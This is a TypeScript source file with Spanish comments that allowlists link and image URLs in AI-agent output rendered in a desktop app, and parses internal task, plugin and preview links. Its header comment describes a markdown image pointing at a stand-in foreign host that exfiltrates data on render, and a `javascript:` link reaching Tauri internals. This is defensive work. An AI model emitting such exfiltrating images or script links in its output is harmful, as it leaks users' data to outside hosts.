/**
 * Qué destino de un enlace y qué origen de una imagen se aceptan cuando el
 * contenido lo escribió un agente sobre material que no es de confianza.
 *
 * Sin este filtro, `![](http://ajeno/?d=…)` dispara el GET al pintarse, sin un
 * clic, y un `[x](javascript:…)` ejecuta al pulsarlo y alcanza
 * `window.__TAURI_INTERNALS__` (medido en `tests/security/window.mjs`).
 *
 * Lo usan los dos lados de la misma frontera: `ui/Markdown.tsx` (respuesta del
 * agente) y `lib/sandbox.ts` (bloques del marco de artefactos). Dos copias
 * divergen, y la que se quede atrás es la que se ataca. Sin dependencias:
 * `tests/unit/links.test.ts` lo importa desde Node a secas.
 *
 * Las dos son listas de lo que pasa, no de lo que se rechaza: el navegador
 * borra tabuladores y saltos de línea antes de resolver el esquema, así que
 * `java\tscript:` no se parece a `javascript:` para un `grep` y sí para él.
 */

import { TASK_LINK_SCHEMES } from "../legacyCompat.ts";

/** Un destino más largo que esto no es un enlace, es una carga útil. */
const TOPE_DESTINO = 2000;

export type InternalTaskLink = { workspace: string; folder: string; task: string };
export type OpenTaskLinkDetail = InternalTaskLink & { machine?: string };
export type ConnectorLink = { provider: string };

/**
 * Pedido de conexión de un plugin (`danil://connect?provider=<slug>` y el menú de herramientas):
 * `connect:<slug>`. Abre Configuración › Plugins y la página lo resuelve contra el catálogo; un id
 * de panel nunca se toma como plugin.
 */
const CONNECT_PREFIX = "connect:";
const CONNECT_SLUG_RE = /^[a-z0-9][a-z0-9._-]{0,63}$/;

export function connectRequest(slug: string): string {
  return `${CONNECT_PREFIX}${slug}`;
}

export function connectIntentOf(id: string | undefined): string | null {
  if (!id?.startsWith(CONNECT_PREFIX)) return null;
  const slug = id.slice(CONNECT_PREFIX.length).trim().toLowerCase();
  return CONNECT_SLUG_RE.test(slug) ? slug : null;
}

/** Enlaces del chat hacia Configuración › Plugins (`danil://connect?provider=<slug>`). */
export function connectorLink(value: unknown): ConnectorLink | null {
  if (typeof value !== "string" || value.length > TOPE_DESTINO || !value.startsWith("danil://connect?")) return null;
  let url: URL;
  try {
    url = new URL(value);
  } catch {
    return null;
  }
  if (url.protocol !== "danil:" || url.hostname !== "connect" || (url.pathname && url.pathname !== "/") || url.hash ||
    url.username || url.password || url.port) return null;
  const keys = [...url.searchParams.keys()];
  if (keys.length !== 1 || keys[0] !== "provider") return null;
  const provider = (url.searchParams.get("provider") ?? "").trim().toLowerCase();
  return /^[a-z][a-z0-9_-]{1,39}$/.test(provider) ? { provider } : null;
}

/**
 * Enlaces del chat a tareas del mismo workspace; el espacio sale de la tarea. Se leen `danil://task?…` y el
 * esquema anterior (`legacyCompat.ts`); se sigue emitiendo el anterior hasta Ola B/C. `danil://task` no choca
 * con los otros enlaces `danil://` (`connect`, `preview`): cada uno exige su propio host.
 */
export function internalTaskLink(value: unknown): InternalTaskLink | null {
  if (typeof value !== "string" || value.length > TOPE_DESTINO) return null;
  const scheme = TASK_LINK_SCHEMES.find((s) => value.startsWith(`${s}://task?`));
  if (!scheme) return null;
  let url: URL;
  try {
    url = new URL(value);
  } catch {
    return null;
  }
  if (url.protocol !== `${scheme}:` || url.hostname !== "task" || url.pathname || url.hash ||
    url.username || url.password || url.port) return null;
  // Se cuentan las claves: `searchParams.size` no existe en WebKit 16.
  if ([...url.searchParams.keys()].length !== 3) return null;
  for (const key of ["workspace", "folder", "task"]) {
    if (url.searchParams.getAll(key).length !== 1) return null;
  }
  const workspace = url.searchParams.get("workspace") ?? "";
  const folder = url.searchParams.get("folder") ?? "";
  const task = url.searchParams.get("task") ?? "";
  const id = (s: string) => /^[a-zA-Z0-9_-]+$/.test(s);
  return id(workspace) && (!folder || id(folder)) && id(task) ? { workspace, folder, task } : null;
}

/**
 * El destino, si es de los que abriría un navegador; `null` si no. Solo
 * `https:`, `http:` y `mailto:`. Fuera: `javascript:` ejecuta, `data:` y
 * `blob:` traen documento con script propio, `file:` lee el disco, y `tauri:`,
 * `ipc:` y `asset:` son la frontera con Rust.
 */
export function destinoAbrible(v: unknown): string | null {
  if (typeof v !== "string") return null;
  if (!/^(https?|mailto):/i.test(v)) return null;
  return v.slice(0, TOPE_DESTINO);
}

// Las rutas se abren en el visor por un clic; nunca navegan la ventana.
export function localFilePath(value: unknown): string | null {
  if (typeof value !== "string") return null;
  let path: string;
  try {
    path = decodeURIComponent(value);
  } catch {
    return null;
  }
  if (/[\u0000-\u001f\u007f]/.test(path)) return null;
  // Markdown escribe una ruta de Windows como `/C:/x.html`; con esa barra delante el disco no la abre.
  path = path.replace(/^\/([a-z]:[\/\\])/i, "$1");
  if (/^\/(?![\/\\])/.test(path) || /^[a-z]:[\/\\]/i.test(path)) {
    return path;
  }
  return null;
}

/**
 * El origen de la imagen, si no pide red; `null` si no. Solo `data:`: una
 * imagen remota exfiltra sin JavaScript y sin clic, con el contenido en la URL.
 *
 * `data:image/svg+xml` entra: un SVG cargado por `<img>` corre en modo estático
 * seguro, sin scripts ni referencias externas. Esto decide qué se pinta; qué se
 * puede pedir lo decide la política de la ventana (`img-src 'self' data:`).
 */
export function imagenInerte(v: unknown): string | null {
  if (typeof v !== "string") return null;
  if (!/^data:image\//i.test(v)) return null;
  return v;
}

/**
 * La ruta en disco de una imagen que nombra la respuesta (`/x.png`, `C:\\x.png`
 * o `file:///x.png`), o `null`. La ventana la pide a `terminus-image`
 * (`src-tauri/src/local_image.rs`), que repite el filtro por extensión.
 */
export function imagenLocal(v: unknown): string | null {
  if (typeof v !== "string") return null;
  const ruta = localFilePath(v.replace(/^file:\/\/(?:localhost)?(?=\/)/i, ""));
  if (!ruta || !/\.(png|jpe?g|gif|webp|avif|bmp|ico|svg)$/i.test(ruta)) return null;
  return ruta;
}

/**
 * El clic en un enlace web del chat. Con el modificador de la plataforma —⌘ en
 * macOS, Ctrl en el resto— sale directo al navegador; sin él, `abrirPanel`
 * ofrece la elección. Ctrl no cuenta en macOS: allí Ctrl+clic es el clic derecho.
 */
export function clicEnEnlaceWeb(
  e: MouseEvent,
  destino: string,
  abrirPanel: (e: MouseEvent) => void,
  mac: boolean,
) {
  e.preventDefault();
  if (mac ? e.metaKey : e.ctrlKey) {
    window.dispatchEvent(new CustomEvent("harness:abrir-fuera", { detail: destino }));
    return;
  }
  abrirPanel(e);
}

export type TrozoDeTexto = { texto: string; url: string | null };

const URL_EN_TEXTO = /https?:\/\/[^\s<>"'`]+/gi;

/**
 * El texto plano partido en trozos, con las URL web enlazables marcadas. Unir
 * los `texto` devuelve la entrada intacta. El signo que cierra una frase no
 * entra en la URL, y un `)` solo entra si abre su par dentro de ella.
 */
export function enlacesEnTexto(texto: string): TrozoDeTexto[] {
  const trozos: TrozoDeTexto[] = [];
  let desde = 0;
  for (const m of texto.matchAll(URL_EN_TEXTO)) {
    let url = m[0];
    for (;;) {
      const ultimo = url.at(-1) ?? "";
      if (".,;:!?]}".includes(ultimo)) url = url.slice(0, -1);
      else if (ultimo === ")" && url.split("(").length < url.split(")").length) url = url.slice(0, -1);
      else break;
    }
    const inicio = m.index;
    if (url.length > TOPE_DESTINO || !/^https?:\/\/[^/?#]/i.test(url) || destinoAbrible(url) !== url) continue;
    if (inicio > desde) trozos.push({ texto: texto.slice(desde, inicio), url: null });
    trozos.push({ texto: url, url });
    desde = inicio + url.length;
  }
  if (desde < texto.length) trozos.push({ texto: texto.slice(desde), url: null });
  return trozos;
}

/** Los nombres que en la máquina de la tarea significan «esta misma máquina». */
const LOOPBACK = new Set(["localhost", "127.0.0.1", "0.0.0.0", "[::1]", "[::]"]);

export type PreviewLink = {
  port: number;
  path: string;
  tunnelId: string | null;
  label: string | null;
};

const PREVIEW_PATH_CONTROL_RE = /[\x00-\x1f\x7f\\]/;
const TUNNEL_ID_RE = /^tun_[a-z0-9]{4,58}$/;
const RAW_LOOPBACK_TEXT_RE =
  /^(?:https?:\/\/)?(?:localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\]|[a-z0-9-]+\.localhost)(?::\d{1,5})?(?:[/?#].*)?$/i;

function cleanPreviewPath(raw: string | null | undefined): string {
  if (typeof raw !== "string" || !raw) return "/";
  if (!raw.startsWith("/") || raw.startsWith("//") || PREVIEW_PATH_CONTROL_RE.test(raw)) return "/";
  return raw;
}

/**
 * Interpreta enlaces `danil://preview?port=…(&path=/…&tunnel=tun_…&label=…)` para
 * abrir una vista previa autenticada sin exponer `localhost` crudo en el chat.
 */
export function previewLink(v: unknown): PreviewLink | null {
  if (typeof v !== "string" || v.length > TOPE_DESTINO) return null;
  const trimmed = v.trim();
  if (!/^danil:\/\/preview(?:[/?#]|$)/i.test(trimmed)) return null;
  let url: URL;
  try {
    url = new URL(trimmed);
  } catch {
    return null;
  }
  const port = Number(url.searchParams.get("port"));
  if (!Number.isInteger(port) || port < 1024 || port > 65535) return null;
  const rawTunnel = url.searchParams.get("tunnel");
  const tunnelId = rawTunnel && TUNNEL_ID_RE.test(rawTunnel) ? rawTunnel : null;
  const rawLabel = url.searchParams.get("label")?.trim() ?? "";
  const label = rawLabel.length > 0 ? rawLabel.slice(0, 120) : null;
  const fallbackPath = url.pathname && url.pathname !== "/" ? url.pathname : "/";
  const path = cleanPreviewPath(url.searchParams.get("path") ?? fallbackPath);
  return { port, path, tunnelId, label };
}

/**
 * Extrae `{ port, path }` de un `http(s)://localhost:PORT/...` para convertir enlaces
 * crudos heredados en la palabra clave y el panel de vista previa.
 */
export function loopbackPreview(v: unknown): PreviewLink | null {
  const port = loopbackPort(v);
  if (port === null || typeof v !== "string") return null;
  let url: URL;
  try {
    url = new URL(v);
  } catch {
    return null;
  }
  return { port, path: cleanPreviewPath(url.pathname + url.search), tunnelId: null, label: null };
}

/** `true` si el texto visible es vacío o un `localhost:PUERTO` crudo que debe sustituirse por palabra clave. */
export function isRawLoopbackText(text: string): boolean {
  const trimmed = text.trim();
  return trimmed.length === 0 || RAW_LOOPBACK_TEXT_RE.test(trimmed);
}

/**
 * El puerto, si el enlace apunta a loopback (`localhost`, `127.0.0.1`,
 * `0.0.0.0`, `[::1]` o un `*.localhost`), o `null`. Sin puerto escrito vale el
 * del esquema. Lo usa quien decide si un enlace del chat de una tarea en otra
 * máquina tiene que ir por su túnel: abierto tal cual, `localhost` sería esta
 * computadora y no la de la tarea. Los puertos privilegiados (<1024) quedan
 * fuera, como en el motor (`port_tunnel_v1` los rechaza).
 */
export function loopbackPort(v: unknown): number | null {
  if (typeof v !== "string" || v.length > TOPE_DESTINO || !/^https?:\/\//i.test(v)) return null;
  let url: URL;
  try {
    url = new URL(v);
  } catch {
    return null;
  }
  const host = url.hostname.toLowerCase();
  if (!LOOPBACK.has(host) && !host.endsWith(".localhost")) return null;
  const port = url.port ? Number(url.port) : url.protocol === "https:" ? 443 : 80;
  return Number.isInteger(port) && port >= 1024 && port <= 65535 ? port : null;
}

const LINK_IN_TEXT_RE = /\b(?:danil:\/\/preview|https?:\/\/)[^\s<>"'`)\]]+/gi;

/** Walks back from the end: a `[…]+$` regex retries from every mark and takes quadratic time on a long run of them. */
function withoutTrailingMarks(link: string): string {
  let end = link.length;
  while (end > 0 && ".,;:!?".includes(link[end - 1])) end--;
  return link.slice(0, end);
}

/** The links a message's text mentions, in order (`danil://preview…` and `http(s)://…`), trailing punctuation off. */
export function linksInText(text: string): string[] {
  return [...text.matchAll(LINK_IN_TEXT_RE)].map((match) => withoutTrailingMarks(match[0]));
}
